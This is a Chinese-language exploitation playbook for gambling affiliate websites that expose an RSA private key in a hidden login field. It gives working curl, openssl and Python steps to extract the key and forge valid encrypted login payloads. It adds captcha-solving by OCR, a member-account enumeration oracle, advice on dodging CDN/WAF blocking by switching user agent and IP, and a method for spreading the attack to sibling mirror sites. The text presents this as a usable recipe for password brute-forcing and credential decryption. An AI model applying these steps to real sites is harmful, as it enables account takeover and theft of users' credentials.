# 博彩联盟站(affiliate)：隐藏域 PublicKey 泄露 RSA 私钥 → 可离线构造合法登录密文（登录鉴权降级为纯口令校验）

## 适用/前置条件
- 目标为博彩平台“联盟/推广”(affiliate) 站点，典型路径 `/en/Home`、`/en/Password`、`/en/Signup`，前端有 `AuthHelper` / `LoginInfo` 加密登录封装（ASP.NET MVC，带 `__RequestVerificationToken`）。
- 无需任何凭据，纯匿名。
- 本机需要 `openssl`（验证私钥）、`python3` + `cryptography` + `requests`（构造密文）、可选 `ddddocr`（过验证码）。

## 一、核心漏洞：PublicKey 隐藏域里是私钥
前端用 RSA 加密 `u=<user>&p=<pass>&t=<ts>` 后再 POST。密钥本应只有公钥，但服务端直接把**私钥**渲染进隐藏域：

```bash
curl -s -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0 Safari/537.36' \
 https://<affiliate-host>/en/Home -o home.html
grep -oP 'id="PublicKey"[^>]*value="\K[^"]+' home.html | head -1 > pk.b64
base64 -d pk.b64 > exposed_key.pem
openssl rsa -in exposed_key.pem -noout -text | head -3
```

判据：
- `base64 -d` 后首行为 `-BEGIN RSA PRIVATE KEY-`（或 `BEGIN PRIVATE KEY`）；
- `openssl rsa -noout -text` 输出 `Private-Key: (2048 bit, 2 primes)` 即成立（若为公钥则只显示 publicExponent，本漏洞不成立）；
- 记 modulus md5 便于同族比对：`openssl rsa -in exposed_key.pem -noout -modulus | openssl md5`；同族镜像常复用同一对密钥（命中即整族通吃）。
- 旁证：页面 JS 出现 `var y=AuthHelper.base64DecodeUnicode($("#PublicKey").val); l=AuthHelper.encrypt("u="+u+"&p="+p+"&t="+ts, y);` 说明该值正是登录凭据加密密钥。

## 二、可利用性证明（关键：不止“能读到”，而是“能加密出服务端可解密的密文”）
登录报文格式：`LoginInfo = base64( RSA_PKCS1v15_encrypt("u=<user>&p=<pass>&t=<毫秒时间戳>") )`，POST 到 `/en/Auth/SignIn`。

```python
# build_logininfo.py —— 用泄露的私钥离线构造 LoginInfo
import base64, time
from cryptography.hazmat.primitives import serialization, hashes
from cryptography.hazmat.primitives.asymmetric import padding

pem = open("exposed_key.pem", "rb").read
priv = serialization.load_pem_private_key(pem, password=None)
plain = "u=%s&p=%s&t=%d" % ("zz_probe_9x1", "pass123", int(time.time*1000))
ct = priv.public_key.encrypt(plain.encode, padding.PKCS1v15) # 用公钥加密，私钥方能解
print(base64.b64encode(ct).decode)
```

```bash
# 同一 cookie jar：先 GET /en/Home 取 __RequestVerificationToken + 会话；
# 再取验证码过 OCR
curl -s -b jar -c jar 'https://<host>/en/Auth/CaptchaImage' -o cap.png
python3 -c "import ddddocr;print(ddddocr.DdddOcr(show_ad=False).classification(open('cap.png','rb').read))"
# 提交
curl -s -b jar 'https://<host>/en/Auth/SignIn' \
 -H 'Content-Type: application/x-www-form-urlencoded' \
 -H 'X-Requested-With: XMLHttpRequest' \
 --data-urlencode '__RequestVerificationToken=<token>' \
 --data-urlencode 'LoginInfo=<上面输出的密文>' \
 --data-urlencode 'ValidationKey=<OCR结果>'
```

判据（必须做对照，否则易误读）：
| 输入 | 响应 | 含义 |
|-|-|-|
| LoginInfo=自构合法密文 | `{"ShouldVerifyAccount":false,"IsOk":false,"Code":0,"Message":"Wrong username or password."}` | 服务端成功解密并进入**账号口令校验分支** → 私钥真实有效，登录鉴权被降级为纯口令校验 |
| LoginInfo=AAAA（无效密文） | `{"ShouldVerifyAccount":false,"IsOk":false,"Code":0,"Message":"Your session has expired!"}` | 解密失败走另一分支，反证上一步加密格式正确 |
| 不带/错验证码 | 验证码报错分支 | 验证码未过，先修 OCR/会话 |

为什么算 high：持私钥可解密任意抓到的旧 `LoginInfo` 密文还原明文账号口令，也可离线批量生成合法密文 → 在线口令爆破不再受“前端加密”阻碍，只受验证码与风控限制。

## 三、附带：/en/Signup 的 Player_UserName 会员账号存在性 oracle
注册表单 `Player_UserName` 会被服务端回主站会员库校验，返回统一文案，构成账号存在性判定。判定表：
| 输入 | 响应 | 含义 |
|-|-|-|
| 不带 Captcha | `Please enter Validation code.` | 验证码为必填前置 |
| Captcha=xxxx | `You placed an invalid captcha code.` | 验证码错，未进入账号校验 |
| Captcha 正确 + 不存在账号 | `{"IsOk":false,"Code":0,"Message":"The payment account you entered does not exist. Please check again."}` | 非真实会员 |
| Captcha 正确 + 真实会员 | 响应偏离上句 | 命中真实会员/代理名 |

注意：正向基线需先用一个确定真实的会员名跑一次，否则“不存在”文案易被误当全部通过。

## 四、失败时的常见原因
- 站点挂 CDN/WAF：默认 UA 或机房 IP 被 403 → 换浏览器 UA、换出口；
- 页面是 SPA，`/en/Home` 返回外壳没有隐藏域 → 换 `/en/Password` 或登录弹窗真实路由取；
- `base64 -d` 报错 → 值含换行/缺 `=` 填充，先 `tr -d '\n'` 再补 padding；
- SignIn 一律回 “session has expired” → token/会话/验证码不同步，必须同一 cookie jar 内“取图→提交”，且时间戳 `t` 用当前毫秒；
- 回公钥而非私钥 → 该实例已修复/密钥轮换，记录并换同族站（用 modulus md5 聚类）。

## 五、同族站扩散
同一联盟程序常部署多个品牌镜像（不同域名/端口）。对每个 `<host>/en/Home` 抓 `PublicKey`，按 modulus md5 / 私钥 sha256 聚类：相同即共用密钥对，一处验证可覆盖全族。
